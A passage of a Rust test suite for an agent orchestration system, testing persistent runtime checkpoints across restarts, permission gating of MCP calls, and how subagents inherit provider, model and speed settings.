        staged_attachments: Arc::new(std::sync::Mutex::new(Vec::new())),
        input_woke_wait: Arc::new(std::sync::atomic::AtomicBool::new(false)),
        session_store: None,
        runtime_worker_id: runtime.worker_id(),
        process_cancellation: CancellationToken::new(),
    });
    let result = runtime
        .execute("borg.semantic_search('alpha')", None, Arc::clone(&host))
        .await
        .unwrap();
    assert_eq!(result.value["content"][0]["text"], "semantic hit");

    let denied = runtime
        .execute("borg.mcp('mcp__borg__read_document', {})", None, host)
        .await
        .expect_err("unapproved MCP calls must remain permission-gated");
    assert!(
        denied
            .to_string()
            .contains("persistent runtime host mutation")
    );
}

#[tokio::test]
async fn persistent_runtime_rehydrates_explicit_checkpoint_after_worker_restart() {
    let command = std::env::var("BORG_PYTHON_RUNTIME").unwrap_or_else(|_| {
        if cfg!(windows) {
            "python".to_string()
        } else {
            "python3".to_string()
        }
    });
    if !tokio::process::Command::new(command)
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }
    let directory = tempdir().unwrap();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let session_id = Uuid::new_v4();
    store.create_session(session_id).await.unwrap();
    let first_autonomy: Option<std::sync::Arc<dyn crate::autonomy::AutonomyStore>> =
        store.autonomy_store().await.unwrap();
    let first = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        session_id,
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        first_autonomy,
        Some(std::sync::Arc::new(store.clone()) as std::sync::Arc<dyn crate::SessionStore>),
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let first_result = first
        .call(
            "runtime_exec",
            json!({
                "code": "borg.checkpoint('v1', {'answer': 42, 'cursor': 7})"
            }),
        )
        .await
        .unwrap();
    assert_eq!(first_result["recovered_from_manifest"], false);
    assert_eq!(first_result["execution_count"], 1);
    drop(first);

    let second_autonomy: Option<std::sync::Arc<dyn crate::autonomy::AutonomyStore>> =
        store.autonomy_store().await.unwrap();
    let second = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        session_id,
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        second_autonomy,
        Some(std::sync::Arc::new(store.clone()) as std::sync::Arc<dyn crate::SessionStore>),
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let status = second
        .call("runtime_exec", json!({ "code": "borg.runtime_status()" }))
        .await
        .unwrap();
    assert_eq!(status["recovered_from_manifest"], true);
    assert_eq!(status["value"]["manifest"]["status"], "running");
    assert_eq!(status["value"]["checkpoints"][0]["key"], "v1");

    let automatically_rehydrated = second
        .call("runtime_exec", json!({ "code": "answer + cursor" }))
        .await
        .unwrap();
    assert_eq!(automatically_rehydrated["value"], 49);

    let restored = second
        .call(
            "runtime_exec",
            json!({ "code": "borg.restore('v1')['state']['answer']" }),
        )
        .await
        .unwrap();
    assert_eq!(restored["value"], 42);
    scratch.discard().await;
}

#[derive(Clone)]
struct CanonicalDogfoodExecutor {
    phase: Arc<AtomicUsize>,
}

impl CanonicalDogfoodExecutor {
    fn new() -> Self {
        Self {
            phase: Arc::new(AtomicUsize::new(0)),
        }
    }
}

#[async_trait::async_trait]
impl crate::AgentTurnExecutor for CanonicalDogfoodExecutor {
    async fn execute(
        &self,
        turn: crate::AgentTurn,
        events: mpsc::Sender<SessionEventKind>,
        _controls: Option<mpsc::Receiver<crate::AgentTurnControl>>,
    ) -> Result<crate::AgentTurnResult> {
        // The canonical fixture performs several store-backed tool calls
        // before it can produce its assistant result. Announce provider
        // progress first so the test-only setup watchdog does not mistake
        // durable tool work for a dead provider under CI load.
        events
            .send(SessionEventKind::ProviderEvent {
                provider: CodingProvider::Codex,
                kind: "test_turn_started".to_string(),
                payload: json!({}),
            })
            .await
            .context("canonical dogfood executor could not announce progress")?;
        let phase = self.phase.fetch_add(1, Ordering::SeqCst);
        let final_text = match phase {
            0 => {
                let goal = turn
                    .agent_tools
                    .call(
                        "create_goal",
                        json!({
                            "objective": "dogfood the canonical persistent workspace",
                            "token_budget": 10_000
                        }),
                    )
                    .await?;
                let goal_id = goal["goal"]["id"]
                    .as_str()
                    .context("created goal did not return an id")?
                    .to_string();

                let plan = turn
                    .agent_tools
                    .call(
                        "update_plan",
                        json!({
                            "plan": [{
                                "content": "retrieve, verify, checkpoint, and recover durable state",
                                "status": "in_progress"
                            }]
                        }),
                    )
                    .await?;
                let plan_id = plan["items"][0]["id"]
                    .as_str()
                    .context("created plan did not return an id")?
                    .to_string();

                let index = turn
                    .agent_tools
                    .call("history_index", json!({"after_sequence": 0, "limit": 100}))
                    .await?;
                let indexed_event_id = index["documents"]
                    .as_array()
                    .and_then(|documents| {
                        documents.iter().find_map(|document| {
                            document["content"]
                                .as_str()
                                .filter(|content| content.contains("lossless-dogfood"))
                                .and_then(|_| document["event_id"].as_str())
                        })
                    })
                    .context("canonical history index did not contain the prompt")?
                    .to_string();

                let adapter = turn
                    .agent_tools
                    .call(
                        "create_retrieval_adapter",
                        json!({
                            "id": "canonical-dogfood",
                            "description": "Find durable session events through the canonical history index",
                            "source": "def retrieve(query):\n    page = borg.history_index(0, 100)\n    return {'query': query, 'event_ids': [row['event_id'] for row in page['documents'] if query and query in row['content']]}\n",
                            "tests": "def test(retrieve, borg):\n    result = retrieve('lossless-dogfood')\n    assert result['event_ids'], result\n    return {'found': len(result['event_ids'])}\n"
                        }),
                    )
                    .await?;
                let adapter_revision = adapter["revision"]
                    .as_str()
                    .context("created retrieval adapter did not return a revision")?
                    .to_string();

                let tested = turn
                    .agent_tools
                    .call(
                        "runtime_exec",
                        json!({
                            "runtime": "python",
                            "code": "borg.test_retrieval_adapter('canonical-dogfood')"
                        }),
                    )
                    .await?;
                anyhow::ensure!(
                    tested["value"]["passed"] == true,
                    "model-authored retrieval adapter test failed: {tested}"
                );

                let retrieved = turn
                    .agent_tools
                    .call(
                        "runtime_exec",
                        json!({
                            "runtime": "python",
                            "code": "borg.retrieval_adapter('canonical-dogfood', 'lossless-dogfood')"
                        }),
                    )
                    .await?;
                let retrieved_event_id = retrieved["value"]["event_ids"]
                    .as_array()
                    .and_then(|ids| ids.first())
                    .and_then(Value::as_str)
                    .context("retrieval adapter returned no canonical event id")?
                    .to_string();
                anyhow::ensure!(
                    retrieved_event_id == indexed_event_id,
                    "adapter did not preserve the indexed canonical locator"
                );

                let resolved = turn
                    .agent_tools
                    .call(
                        "query_history",
                        json!({"event_id": retrieved_event_id, "limit": 1}),
                    )
                    .await?;
                anyhow::ensure!(
                    resolved["hits"]
                        .as_array()
                        .is_some_and(|hits| !hits.is_empty()),
                    "retrieved history locator did not resolve canonically"
                );

                let checkpoint_state = json!({
                    "goal_id": goal_id,
                    "plan_id": plan_id,
                    "adapter_revision": adapter_revision,
                    "history_event_id": retrieved_event_id,
                    "cursor": index["next_after_sequence"]
                });
                let checkpoint_code = format!(
                    "borg.checkpoint('canonical-dogfood', {})",
                    serde_json::to_string(&checkpoint_state)?
                );
                let checkpoint = turn
                    .agent_tools
                    .call(
                        "runtime_exec",
                        json!({"runtime": "python", "code": checkpoint_code}),
                    )
                    .await?;
                anyhow::ensure!(
                    checkpoint["value"]["key"] == "canonical-dogfood",
                    "runtime checkpoint was not persisted"
                );
                serde_json::to_string(&json!({
                    "phase": 1,
                    "goal_id": goal_id,
                    "plan_id": plan_id,
                    "event_id": retrieved_event_id
                }))?
            }
            1 => {
                let goal = turn.agent_tools.call("get_goal", json!({})).await?;
                anyhow::ensure!(
                    goal["goal"]["status"] == "active",
                    "goal was not recovered as active: {goal}"
                );
                let plan = turn.agent_tools.call("get_plan", json!({})).await?;
                let plan_id = plan["items"][0]["id"]
                    .as_str()
                    .context("recovered plan did not contain its id")?
                    .to_string();

                let status = turn
                    .agent_tools
                    .call(
                        "runtime_exec",
                        json!({
                            "runtime": "python",
                            "code": "borg.runtime_status()"
                        }),
                    )
                    .await?;
                anyhow::ensure!(
                    status["recovered_from_manifest"] == true,
                    "runtime did not report recovery from the prior worker: {status}"
                );
                let automatically_restored = turn
                    .agent_tools
                    .call(
                        "runtime_exec",
                        json!({
                            "runtime": "python",
                            "code": "plan_id"
                        }),
                    )
                    .await?;
                anyhow::ensure!(
                    automatically_restored["value"] == plan_id,
                    "checkpoint namespace was not automatically rehydrated: {automatically_restored}"
                );
                let restored = turn
                    .agent_tools
                    .call(
                        "runtime_exec",
                        json!({
                            "runtime": "python",
                            "code": "borg.restore('canonical-dogfood')"
                        }),
                    )
                    .await?;
                anyhow::ensure!(
                    restored["value"]["state"]["plan_id"] == plan_id,
                    "checkpoint did not restore the durable plan identity: {restored}"
                );

                let retrieved = turn
                    .agent_tools
                    .call(
                        "runtime_exec",
                        json!({
                            "runtime": "python",
                            "code": "borg.retrieval_adapter('canonical-dogfood', 'lossless-dogfood')"
                        }),
                    )
                    .await?;
                anyhow::ensure!(
                    retrieved["value"]["event_ids"]
                        .as_array()
                        .is_some_and(|ids| !ids.is_empty()),
                    "persisted retrieval adapter did not work after restart"
                );

                turn.agent_tools
                    .call(
                        "update_plan",
                        json!({
                            "plan": [{
                                "id": plan_id,
                                "content": "retrieve, verify, checkpoint, and recover durable state",
                                "status": "completed"
                            }]
                        }),
                    )
                    .await?;
                let completed = turn
                    .agent_tools
                    .call("update_goal", json!({"status": "complete"}))
                    .await?;
                anyhow::ensure!(
                    completed["goal"]["status"] == "complete",
                    "goal did not reach its terminal state: {completed}"
                );
                "{\"phase\":2,\"recovered\":true}".to_string()
            }
            other => anyhow::bail!("unexpected dogfood executor phase {other}"),
        };

        events
            .send(SessionEventKind::Message {
                message_id: Uuid::new_v4(),
                actor: EventActor::Assistant,
                text: final_text.clone(),
                attachments: Vec::new(),
                status: MessageStatus::Complete,
                delivery: None,
            })
            .await
            .context("dogfood executor event receiver closed")?;
        Ok(crate::AgentTurnResult {
            provider_session_id: Some("canonical-dogfood".to_string()),
            final_text,
        })
    }
}

async fn run_canonical_dogfood_actor(
    directory: &Path,
    session_id: Uuid,
    store: Arc<crate::session_store::postgres::PostgresSessionStore>,
    executor: Arc<dyn crate::AgentTurnExecutor>,
    send_prompt: bool,
) -> Result<Vec<crate::SessionEvent>> {
    let mut session_launch = launch();
    session_launch.cwd = directory.to_path_buf();
    session_launch.permission_mode = PermissionMode::FullAccess;
    session_launch.capabilities.subagents = false;
    session_launch.capabilities.multiplayer = false;

    let lock_path = directory.join(format!("{session_id}.lock"));
    let writer = crate::SessionWriterLease::acquire(&lock_path)?;
    let (command_tx, command_rx) = mpsc::channel(8);
    let (event_tx, mut event_rx) = mpsc::channel(1_024);
    let session_root = directory.to_path_buf();
    let actor = tokio::spawn(async move {
        crate::run_agent_session_with_store_and_writer(
            &session_root,
            session_id,
            session_launch,
            command_rx,
            event_tx,
            executor,
            store,
            writer,
        )
        .await
    });

    let message_id = send_prompt.then(Uuid::new_v4);
    if let Some(message_id) = message_id {
        command_tx
            .send(HostCommand::Prompt {
                session_id,
                message_id,
                text: "lossless-dogfood needle".to_string(),
                attachments: Vec::new(),
                output_schema: None,
                delivery: PromptDelivery::Queue,
            })
            .await
            .context("send canonical dogfood prompt")?;
    }

    let mut delivered = Vec::new();
    loop {
        let event = tokio::time::timeout(Duration::from_secs(30), event_rx.recv())
            .await
            .context("timed out waiting for canonical dogfood turn")?
            .context("canonical dogfood actor closed its event stream")?;
        let completed = matches!(
            &event.kind,
            SessionEventKind::TurnCompleted {
                message_id: completed_id,
                error: None,
                ..
            } if message_id.is_none_or(|message_id| *completed_id == message_id)
        );
        delivered.push(event);
        if completed {
            break;
        }
    }

    command_tx
        .send(HostCommand::Stop { session_id })
        .await
        .context("stop canonical dogfood actor")?;
    drop(command_tx);
    tokio::time::timeout(Duration::from_secs(30), actor)
        .await
        .context("timed out stopping canonical dogfood actor")??
        .context("canonical dogfood actor task failed")?;
    Ok(delivered)
}

#[tokio::test]
async fn canonical_runtime_dogfood_completes_goal_through_restart() {
    let command = std::env::var("BORG_PYTHON_RUNTIME").unwrap_or_else(|_| {
        if cfg!(windows) {
            "python".to_string()
        } else {
            "python3".to_string()
        }
    });
    if !tokio::process::Command::new(command)
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }

    let directory = tempdir().unwrap();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    let session_id = Uuid::new_v4();
    store.create_session(session_id).await.unwrap();
    let executor = Arc::new(CanonicalDogfoodExecutor::new());

    let first_events = run_canonical_dogfood_actor(
        directory.path(),
        session_id,
        store.clone(),
        executor.clone(),
        true,
    )
    .await
    .unwrap();
    assert!(first_events.iter().any(|event| matches!(
        event.kind,
        SessionEventKind::TurnCompleted { error: None, .. }
    )));

    let second_events =
        run_canonical_dogfood_actor(directory.path(), session_id, store.clone(), executor, false)
            .await
            .unwrap();
    assert!(second_events.iter().any(|event| matches!(
        event.kind,
        SessionEventKind::TurnCompleted { error: None, .. }
    )));

    let state = store.state(session_id).await.unwrap();
    assert_eq!(state.goal.unwrap().status, crate::GoalStatus::Complete);
    assert_eq!(state.todos.len(), 1);
    assert_eq!(state.todos[0].status, crate::PlanItemStatus::Completed);
    assert!(
        store
            .runtime_checkpoint(session_id, Some("canonical-dogfood"))
            .await
            .unwrap()
            .unwrap()
            .state["cursor"]
            .as_u64()
            .is_some_and(|cursor| cursor > 0)
    );
    scratch.discard().await;
}

async fn bind_test_team(
    directory: &Path,
    store: &crate::session_store::postgres::PostgresSessionStore,
    root: Uuid,
    children: &[Uuid],
) {
    let workspace = store
        .workspace_store()
        .await
        .unwrap()
        .expect("session store exposes the canonical workspace projection");
    let human = crate::local_human_participant_id("Human");
    workspace
        .ensure_execution_workspace(root, "test team", human, "Human", root, "Director")
        .await
        .unwrap();
    for child in children {
        let lock_path = child_lock_path(directory, *child);
        let _writer = crate::SessionWriterLease::acquire(&lock_path).unwrap();
        store.register_child_session(root, *child).await.unwrap();
        workspace
            .ensure_execution_workspace(root, "test team", human, "Human", *child, "Worker")
            .await
            .unwrap();
    }
}

#[test]
fn child_identity_is_stable_and_inherits_execution_context() {
    let root = Uuid::new_v4();
    let mut table = SubagentTable {
        root_session_id: root,
        max_children: 2,
        entries: HashMap::new(),
        task_names: HashMap::new(),
        parking: None,
        resume_after_restore: Vec::new(),
    };
    let child = table.reserve("review_api", &launch()).unwrap();
    assert_eq!(child.parent_session_id, root);
    assert_eq!(child.task_name, "/root/review_api");
    assert_eq!(child.provider, CodingProvider::Codex);
    assert_eq!(child.model.as_deref(), Some("gpt-test"));
    assert_eq!(table.resolve("review_api").unwrap(), child.session_id);
    assert_eq!(table.resolve("/root/review_api").unwrap(), child.session_id);
    assert_eq!(
        table
            .resolve(&format!("participant:{}", child.session_id))
            .unwrap(),
        child.session_id
    );
    assert_eq!(
        table
            .resolve(&format!("participant:{}", table.root_session_id))
            .unwrap(),
        table.root_session_id
    );
    assert_eq!(
        table
            .resolve(&format!("session:{}", child.session_id))
            .unwrap(),
        child.session_id
    );
}

/// A child spawned without a provider, or with a provider but no model, runs on
/// the lane its parent is on *now* rather than the lane the parent session was
/// launched on.
///
/// The failure this protects is a fan-out: a session that has switched provider
/// or model since it started hands every child the lane it was launched with, so
/// each child first fails on a route the parent is not even using
/// ("this session retains its Codex compatibility route") and then fails again
/// when the caller names a provider without a model ("OpenCode native sessions
/// require an explicit model"). The caller cannot tell the two apart from the
/// refusals, and every child dies before doing any work.
#[tokio::test]
async fn a_child_without_a_lane_inherits_the_parent_live_lane() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();

    // The session was launched on Codex, and the host it runs on offers the
    // provider it has since switched to.
    let mut root_launch = launch();
    root_launch.capabilities.multiplayer = false;
    root_launch.fast = Some(true);
    root_launch.cwd = directory.path().to_path_buf();
    root_launch
        .capabilities
        .provider_capabilities
        .push(crate::ProviderCapability {
            provider: CodingProvider::OpenCode,
            installed: true,
            version: Some("test".to_string()),
            authenticated: true,
            auth_detail: Some("test credentials".to_string()),
            auth_methods: vec![crate::ProviderAuthMethod::Subscription],
            can_spawn: true,
            usage: None,
            billing: None,
            accounts: Vec::new(),
            account_strategy: None,
        });
    // Its own turns have run on OpenCode since the switch: this is the lane the
    // parent is really on, and the one its children must inherit.
    store
        .append(SessionEvent::new(
            root,
            0,
            SessionEventKind::SessionConfigured {
                cwd: directory.path().to_path_buf(),
                provider: CodingProvider::OpenCode,
                model: Some("opencode-go/deepseek-v4.1-flash".to_string()),
                effort: None,
                fast: false,
                ultrafast: false,
                response_language: crate::ResponseLanguage::Auto,
                permission_mode: PermissionMode::Manual,
                speed_support: Default::default(),
            },
        ))
        .await
        .unwrap();

    let prompts = Arc::new(StdMutex::new(Vec::new()));
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch.clone(),
        2,
        Arc::new(RecordingPeerExecutor {
            prompts: Arc::clone(&prompts),
        }),
        store,
    )
    .unwrap();

    let defaulted = coordinator
        .subagent_launch(
            coordinator.root_session_id,
            &SpawnSubagent {
                desktop: false,
                task_name: "defaulted".to_string(),
                message: "Complete the bounded task.".to_string(),
                provider: None,
                model: None,
                effort: None,
                fast: None,
                ultrafast: None,
            },
        )
        .await
        .expect("a child with no lane named resolves the parent lane");
    assert_ne!(
        defaulted.provider, root_launch.provider,
        "the launch lane is not the parent live lane"
    );
    assert_eq!(defaulted.provider, CodingProvider::OpenCode);
    assert_eq!(
        defaulted.fast,
        Some(false),
        "inherit live speed, not stale launch mode"
    );
    assert_eq!(
        defaulted.model.as_deref(),
        Some("opencode-go/deepseek-v4.1-flash")
    );

    // Naming the provider without a model resolves the model with it, rather
    // than handing the child a provider it cannot run on.
    let named = coordinator
        .subagent_launch(
            coordinator.root_session_id,
            &SpawnSubagent {
                desktop: false,
                task_name: "named_provider".to_string(),
                message: "Complete the bounded task.".to_string(),
                provider: Some(CodingProvider::OpenCode),
                model: None,
                effort: None,
                fast: None,
                ultrafast: None,
            },
        )
        .await
        .expect("a provider named without a model still resolves a lane");
    assert_eq!(named.provider, CodingProvider::OpenCode);
    assert_eq!(
        named.model.as_deref(),
        Some("opencode-go/deepseek-v4.1-flash")
    );

    // And the child actually runs: the whole path, through the tool the model
    // calls, reaches a turn on that lane.
    let spawned = coordinator
        .call_tool(
            "spawn_agent",
            json!({
                "action": "delegate task",
                "task_name": "inherit_lane",
                "message": "Complete the bounded task."
            }),
        )
        .await
        .unwrap();
    assert_eq!(spawned["provider"], "open_code", "{spawned}");
    assert_eq!(
        spawned["model"], "opencode-go/deepseek-v4.1-flash",
        "{spawned}"
    );
    let child = Uuid::parse_str(spawned["session_id"].as_str().unwrap()).unwrap();
    tokio::time::timeout(Duration::from_secs(10), async {
        loop {
            if coordinator.get(child).await.unwrap().status == SubagentStatus::Ready {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("the defaulted child should take its turn");
    assert!(
        prompts
            .lock()
            .unwrap()
            .iter()
            .any(|prompt| prompt.contains("bounded task")),
        "the child ran its assignment as a turn"
    );

    coordinator.stop_all().await;
    scratch.discard().await;
}

/// Every roster worker is the director's child, so a team member that
/// delegates must not claim one. It used to take whichever compatible worker
/// was idle -- the director's, with unrelated context and a last answer the
/// claim dropped, or the member's own seat between turns -- and the worker
/// then reported to the director without knowing who had asked.
#[tokio::test]
async fn a_member_delegation_spawns_fresh_and_names_the_requester() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let prompts = Arc::new(StdMutex::new(Vec::new()));
    let executor = RecordingPeerExecutor {
        prompts: Arc::clone(&prompts),
    };
    let mut root_launch = launch();
    root_launch.capabilities.multiplayer = false;
    root_launch.cwd = directory.path().to_path_buf();
    // Room for a third worker, so declining to reuse can actually spawn
    // instead of being refused by the cap and passing for the wrong reason.
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        3,
        Arc::new(executor),
        store,
    )
    .unwrap();
    let settle = |session_id: Uuid| {
        let coordinator = &coordinator;
        async move {
            let mut activity = coordinator.subscribe();
            tokio::time::timeout(Duration::from_secs(30), async {
                loop {
                    let worker = coordinator.get(session_id).await.unwrap();
                    if worker.status == SubagentStatus::Ready {
                        break;
                    }
                    assert!(
                        !matches!(
                            worker.status,
                            SubagentStatus::Failed | SubagentStatus::Stopped
                        ),
                        "assignment failed to settle: {worker:?}"
                    );
                    activity.recv().await.expect("worker activity stream");
                }
            })
            .await
            .expect("assignment should settle");
        }
    };

    let idle = coordinator
        .call_tool(
            "spawn_agent",
            json!({"task_name": "director_task", "message": "Complete the director's task."}),
        )
        .await
        .unwrap();
    let idle = Uuid::parse_str(idle["session_id"].as_str().unwrap()).unwrap();
    settle(idle).await;
    let member = coordinator
        .call_tool(
            "spawn_agent",
            json!({"task_name": "member", "message": "Lead the member's task."}),
        )
        .await
        .unwrap();
    let member = Uuid::parse_str(member["session_id"].as_str().unwrap()).unwrap();
    settle(member).await;
    let idle_answer = coordinator.get(idle).await.unwrap().final_text;

    let member_identity = coordinator.identity_prompt(member).await.unwrap();
    assert!(member_identity.contains("Your children are /root/member/<name>"));
    let director_identity = coordinator.identity_prompt(root).await.unwrap();
    assert!(director_identity.contains("Your children are /root/<name>"));

    // Both workers are idle and compatible, so the claim filter would have
    // matched either of them.
    let helper = coordinator
        .call_tool_as(
            member,
            "spawn_agent",
            json!({"task_name": "helper", "message": "Complete the member's subtask."}),
        )
        .await
        .unwrap();
    assert_eq!(helper["reused"], false);
    assert_eq!(helper["assignment_task_name"], "/root/member/helper");
    let helper = Uuid::parse_str(helper["session_id"].as_str().unwrap()).unwrap();
    assert_ne!(helper, idle);
    assert_ne!(helper, member);
    assert_eq!(
        coordinator.get(helper).await.unwrap().parent_session_id,
        member
    );
    assert_eq!(
        coordinator
            .resolve_snapshot("/root/member/helper")
            .await
            .unwrap()
            .session_id,
        helper
    );

    // Neither idle worker was renamed or lost its answer.
    let director_worker = coordinator.get(idle).await.unwrap();
    assert_eq!(director_worker.task_name, "/root/director_task");
    assert_eq!(director_worker.final_text, idle_answer);
    assert_eq!(
        coordinator.get(member).await.unwrap().task_name,
        "/root/member"
    );

    // The fresh worker is told who asked and how to reach them.
    settle(helper).await;
    let recorded = prompts.lock().unwrap().clone();
    let assignment = recorded
        .iter()
        .find(|prompt| prompt.contains("member's subtask"))
        .expect("the helper should receive its assignment");
    assert!(assignment.contains("Requested by team member /root/member"));
    assert!(
        assignment.contains(&format!("session:{member}")),
        "{assignment}"
    );
    assert!(
        recorded
            .iter()
            .filter(|prompt| prompt.contains("Requested by team member"))
            .count()
            == 1,
        "the director's own assignments carry no requester note"
    );

    // The director also leaves its existing tasks intact.
    let reassigned = coordinator
        .call_tool(
            "spawn_agent",
            json!({"task_name": "director_followup", "message": "Complete another task."}),
        )
        .await
        .unwrap();
    assert_eq!(reassigned["reused"], false);

    coordinator.stop_all().await;
    scratch.discard().await;
}

struct FastPeerExecutor(RecordingPeerExecutor);

#[async_trait::async_trait]
impl crate::AgentTurnExecutor for FastPeerExecutor {
    async fn execute(
        &self,
        turn: crate::AgentTurn,
        events: mpsc::Sender<SessionEventKind>,
        controls: Option<mpsc::Receiver<crate::AgentTurnControl>>,
    ) -> Result<crate::AgentTurnResult> {
        self.0.execute(turn, events, controls).await
    }

    async fn speed_support(
        &self,
        provider: CodingProvider,
        model: &str,
        _context: Option<&crate::RuntimeProviderContext>,
    ) -> Result<crate::SpeedSupport> {
        Ok(crate::SpeedSupport {
            fast: provider == CodingProvider::Codex && model == "gpt-6-sol",
            ultrafast: provider == CodingProvider::Codex && model == "gpt-6-sol",
        })
    }
}

#[tokio::test]
async fn subagent_speed_overrides_live_inheritance_without_reusing_workers() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let mut root_launch = launch();
    root_launch.capabilities.multiplayer = false;
    root_launch.cwd = directory.path().to_path_buf();
    store
        .append(SessionEvent::new(
            root,
            0,
            SessionEventKind::SessionConfigured {
                cwd: root_launch.cwd.clone(),
                provider: root_launch.provider,
                model: root_launch.model.clone(),
                effort: root_launch.effort.clone(),
                fast: true,
                ultrafast: false,
                response_language: root_launch.response_language,
                permission_mode: root_launch.permission_mode,
                speed_support: crate::SpeedSupport {
                    fast: true,
                    ultrafast: true,
                },
            },
        ))
        .await
        .unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        2,
        Arc::new(RecordingPeerExecutor::default()),
        store.clone(),
    )
    .unwrap();

    let mut first_fast = None;
    for (task_name, speed, reused) in [
        ("inherited_fast", None, false),
        ("standard", Some(false), false),
        ("explicit_fast", Some(true), false),
    ] {
        let mut args = json!({ "task_name": task_name, "message": "Complete this bounded task." });
        if let Some(fast) = speed {
            args["fast"] = json!(fast);
        }
        let mut activity = coordinator.subscribe();
        let result = coordinator.call_tool("spawn_agent", args).await.unwrap();
        let id = Uuid::parse_str(result["session_id"].as_str().unwrap()).unwrap();
        assert_eq!(result["reused"], reused);
        assert_eq!(result["fast"], speed.unwrap_or(true));
        if task_name == "inherited_fast" {
            first_fast = Some(id);
        }
        if task_name == "explicit_fast" {
            assert_ne!(Some(id), first_fast);
        }
        tokio::time::timeout(Duration::from_secs(5), async {
            loop {
                if coordinator.get(id).await.unwrap().status == SubagentStatus::Ready {
                    break;
                }
                activity.recv().await.unwrap();
            }
        })
        .await
        .unwrap();
        let config = store.state(id).await.unwrap().configuration.unwrap();
        assert_eq!(config.fast, speed.unwrap_or(true));
        assert!(!config.ultrafast);
    }
    let cross_provider = coordinator
        .subagent_launch(
            coordinator.root_session_id,
            &SpawnSubagent {
                desktop: false,
                task_name: "cross_provider".into(),
                message: "Complete this task.".into(),
                provider: Some(CodingProvider::Claude),
                model: None,
                effort: None,
                fast: None,
                ultrafast: None,
            },
        )
        .await
        .unwrap();
    assert!(!cross_provider.fast.unwrap_or(false));
    assert!(!cross_provider.ultrafast.unwrap_or(false));
    let conflict = coordinator.call_tool("spawn_agent", json!({
        "task_name": "conflicting", "message": "Complete this task.", "fast": true, "ultrafast": true,
    })).await.unwrap_err();
    assert!(conflict.to_string().contains("choose either"));
    coordinator.stop_all().await;
    scratch.discard().await;
}

/// A model switch must not rotate the worker, lose its conversation, or
/// revert to the launch lane when that child is resumed after a stop.
#[tokio::test]
#[cfg(unix)]
async fn configure_agent_self_and_current_uuid_apply_inside_the_live_root_turn() {
    struct SelfConfiguring;
    #[async_trait::async_trait]
    impl crate::AgentTurnExecutor for SelfConfiguring {
        async fn speed_support(
            &self,
            _: CodingProvider,
            _: &str,
            _: Option<&crate::RuntimeProviderContext>,
        ) -> Result<crate::SpeedSupport> {
            Ok(crate::SpeedSupport {
                fast: true,
                ultrafast: false,
            })
        }
        async fn execute(
            &self,
            turn: crate::AgentTurn,
            _: mpsc::Sender<SessionEventKind>,
            _: Option<mpsc::Receiver<crate::AgentTurnControl>>,
        ) -> Result<crate::AgentTurnResult> {
            if turn.prompt_delta.contains("configure self") {
                let result = turn
                    .agent_tools
                    .call(
                        "configure_agent",
                        json!({"target":"self","fast":true,"effort":"medium"}),
                    )
                    .await
                    .expect("self configuration must succeed inside its own turn");
                assert_eq!(result["agent"]["session_id"], turn.session_id.to_string());
                assert_eq!(result["agent"]["fast"], true);
                assert_eq!(result["agent"]["effort"], "medium");
            } else {
                assert_eq!(turn.fast, Some(false));
                assert_eq!(turn.effort.as_deref(), Some("high"));
                assert!(
                    turn.prompt.contains("configure self"),
                    "configuration lost the conversation"
                );
            }
            Ok(crate::AgentTurnResult {
                provider_session_id: Some("same-live-session".into()),
                final_text: "configured without restart".into(),
            })
        }
    }
    let directory = tempfile::Builder::new()
        .prefix("borg-config-")
        .tempdir_in("/tmp")
        .unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    let mut request = launch();
    request.cwd = directory.path().to_path_buf();
    request.model = Some(
        CodingProvider::Codex
            .model_catalog()
            .unwrap()
            .default_model
            .to_string(),
    );
    request.initial_prompt = Some("configure self and preserve this conversation".into());
    let executor = Arc::new(SelfConfiguring);
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        request.clone(),
        2,
        executor.clone(),
        store.clone(),
    )
    .unwrap();
    let writer = crate::SessionWriterLease::try_acquire(child_lock_path(directory.path(), root))
        .unwrap()
        .unwrap();
    let (commands, receiver) = mpsc::channel(16);
    let (_priority_commands, priority_receiver) = mpsc::channel(8);
    let (events, mut output) = mpsc::channel(128);
    let server = crate::LocalSessionControlServer::start(
        crate::session_control_socket_path(directory.path(), root),
        root,
        &writer,
        commands.clone(),
    )
    .unwrap();
    let actor = tokio::spawn(boxed_agent_store_session(
        directory.path().to_path_buf(),
        root,
        request,
        receiver,
        priority_receiver,
        crate::SessionInterrupt::default(),
        events,
        executor,
        store.clone(),
        writer,
        coordinator.clone(),
    ));
    async fn ready(output: &mut mpsc::Receiver<SessionEvent>) {
        tokio::time::timeout(Duration::from_secs(10), async {
            let mut completed = false;
            loop {
